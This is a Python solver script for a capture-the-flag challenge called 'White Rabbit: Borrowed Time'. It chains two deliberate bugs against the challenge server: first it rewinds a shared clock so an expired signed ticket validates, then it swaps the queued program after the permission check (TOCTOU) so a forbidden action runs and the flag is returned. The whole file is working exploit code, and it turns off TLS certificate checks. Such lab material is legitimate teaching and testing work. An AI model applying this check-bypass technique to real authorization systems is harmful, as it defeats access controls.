#!/usr/bin/env python3
"""
Automated solver for "White Rabbit: Borrowed Time".

Reproduces the intended two-bug chain end to end and prints the flag:

  1. read the diagnostic export -> the signed service ticket + the safe program id;
  2. start the attempt (90 s real timer; virtual clock runs from tick 60, ticket already expired);
  3. SHARED-CLOCK ALIASING: rehearse/seek the clock back into the ticket window (tick 43) and pause
     it there -- this also rewinds the clock the permission service and the executor read;
  4. enqueue the SAFE program under the ticket (signature + program_hash + window all pass);
  5. TOCTOU: edit that program_id to a full 180-degree ear turn -> a new revision the job still
     points at;
  6. resume the clock; at the launch tick the executor re-resolves program_id to the latest
     revision and actuates 180 degrees. The server records the real turn and streams the flag over
     the WebSocket to this session only.

Stdlib only (no pip). Usage:  python3 solve.py http://HOST:PORT
"""
import json
import os
import socket
import ssl
import sys
import time
import base64
from http.client import HTTPConnection, HTTPSConnection
from urllib.parse import urlparse


def log(msg):
    print(f"[*] {msg}", file=sys.stderr, flush=True)


class Client:
    """Tiny HTTP client that keeps the session cookie."""

    def __init__(self, base):
        u = urlparse(base)
        self.https = u.scheme == "https"
        self.host = u.hostname
        self.port = u.port or (443 if self.https else 80)
        self.sid = None

    def _conn(self):
        if self.https:
            return HTTPSConnection(self.host, self.port, timeout=15, context=ssl._create_unverified_context())
        return HTTPConnection(self.host, self.port, timeout=15)

    def request(self, method, path, body=None):
        c = self._conn()
        headers = {"Accept": "application/json"}
        data = None
        if body is not None:
            data = json.dumps(body).encode()
            headers["Content-Type"] = "application/json"
        if self.sid and "?" not in path:
            path = path + "?s=" + self.sid
        c.request(method, path, body=data, headers=headers)
        resp = c.getresponse()
        raw = resp.read()
        c.close()
        try:
            data_j = json.loads(raw.decode() or "{}")
        except ValueError:
            data_j = {}
        if not self.sid and isinstance(data_j, dict) and data_j.get("session"):
            self.sid = data_j["session"]       # adopt the token the bootstrap handed us
        return resp.status, data_j

    def get(self, path):
        return self.request("GET", path)

    def post(self, path, body=None):
        return self.request("POST", path, body or {})


class WS:
    """Minimal RFC6455 client: handshake + read unmasked text frames."""

    def __init__(self, host, port, path, https=False):
        raw = socket.create_connection((host, port), timeout=15)
        if https:
            raw = ssl._create_unverified_context().wrap_socket(raw, server_hostname=host)
        key = base64.b64encode(os.urandom(16)).decode()
        req = (
            f"GET {path} HTTP/1.1\r\nHost: {host}:{port}\r\n"
            "Upgrade: websocket\r\nConnection: Upgrade\r\n"
            f"Sec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\n\r\n"
        )
        raw.sendall(req.encode())
        self.s = raw
        self.s.settimeout(15)
        self.buf = b""
        while b"\r\n\r\n" not in self.buf:
            chunk = self.s.recv(4096)
            if not chunk:
                raise ConnectionError("ws handshake failed")
            self.buf += chunk
        head, self.buf = self.buf.split(b"\r\n\r\n", 1)
        if b"101" not in head.split(b"\r\n", 1)[0]:
            raise ConnectionError(f"ws handshake: {head[:40]!r}")

    def _recv(self, n):
        while len(self.buf) < n:
            chunk = self.s.recv(4096)
            if not chunk:
                raise ConnectionError("ws closed")
            self.buf += chunk
        out, self.buf = self.buf[:n], self.buf[n:]
        return out

    def read_text(self):
        b0, b1 = self._recv(2)
        opcode = b0 & 0x0F
        masked = b1 & 0x80
        ln = b1 & 0x7F
        if ln == 126:
            ln = int.from_bytes(self._recv(2), "big")
        elif ln == 127:
            ln = int.from_bytes(self._recv(8), "big")
        mask = self._recv(4) if masked else b""
        payload = self._recv(ln)
        if masked:
            payload = bytes(payload[i] ^ mask[i % 4] for i in range(ln))
        if opcode == 0x8:
            raise ConnectionError("ws close frame")
        if opcode == 0x1:
            return payload.decode()
        return None  # ping/pong/binary — ignore


def expect(label, status, body):
    if body.get("type") == "rejected" or status >= 400:
        raise SystemExit(f"[!] {label} rejected: {body!r} (status {status})")
    return body


def main():
    if len(sys.argv) != 2:
        print("usage: solve.py http://HOST:PORT", file=sys.stderr)
        return 2
    base = sys.argv[1].rstrip("/")
    cli = Client(base)

    # mint a session token (returned in the state body; threaded as ?s= on every call + the WS)
    cli.get("/api/state")
    if not cli.sid:
        raise SystemExit("[!] could not obtain a session token")
    log(f"session: {cli.sid}")

    # 1. diagnostics -> ticket + safe program id
    _, diag = cli.get("/api/diagnostics")
    ticket = diag["service_ticket"]
    pid = diag["safe_program"]["program_id"]
    log(f"device {diag['device_id']} round {diag['round_id']} · program {pid}")
    log(f"ticket window [{ticket['not_before_tick']},{ticket['expires_tick']}) · hash "
        f"{ticket['program_hash'][:16]}…")

    # open the win channel BEFORE we trigger execution so we never miss it
    u = urlparse(base)
    ws = WS(u.hostname, u.port or (443 if u.scheme == "https" else 80),
            "/ws?s=" + cli.sid, https=(u.scheme == "https"))
    log("win channel open")

    # 2. start the real attempt (clock runs from 60; ticket already expired there)
    expect("attempt/start", *_r(cli.post("/api/attempt/start")))

    # 3. aliasing: drag the shared clock back into the ticket window and freeze it
    seek_tick = (ticket["not_before_tick"] + ticket["expires_tick"]) / 2.0  # 45 -> inside [42,48)
    expect("rehearse/seek", *_r(cli.post("/api/rehearse/seek", {"tick": seek_tick})))
    expect("rehearse/pause", *_r(cli.post("/api/rehearse/pause")))
    log(f"clock dragged to {seek_tick} and paused")

    # 4. enqueue the SAFE program — signature / program_hash / window all verify now
    enq = expect("queue/enqueue", *_r(cli.post("/api/queue/enqueue",
                                               {"ticket": ticket, "program_id": pid})))
    log(f"queued {enq['job_id']}: checked rev {enq['checked_revision']}, "
        f"launch tick {enq['launch_tick']}")

    # 5. TOCTOU: swap the program under the same program_id to a full 180 turn
    ed = expect("program/edit", *_r(cli.post("/api/program/edit",
                                             {"program_id": pid,
                                              "movements": [{"part": "ears", "angle": 180}]})))
    log(f"edited to revision {ed['revision_id']} (ears 180°) — job still points at {pid}")

    # 6. resume: the executor fires at the launch tick and runs the LATEST revision
    expect("rehearse/resume", *_r(cli.post("/api/rehearse/resume")))
    log("clock resumed — waiting for the executor to actuate 180°…")

    deadline = time.time() + 20
    while time.time() < deadline:
        try:
            msg = ws.read_text()
        except (socket.timeout, ConnectionError) as e:
            log(f"ws: {e}")
            break
        if not msg:
            continue
        m = json.loads(msg)
        if m.get("type") == "win":
            print(m["flag"])
            return 0
    print("[!] no win received — flag not captured", file=sys.stderr)
    return 1


def _r(pair):
    """Adapt (status, body) -> (label-less) for expect(); expect takes (label,status,body)."""
    status, body = pair
    return status, body


if __name__ == "__main__":
    raise SystemExit(main())
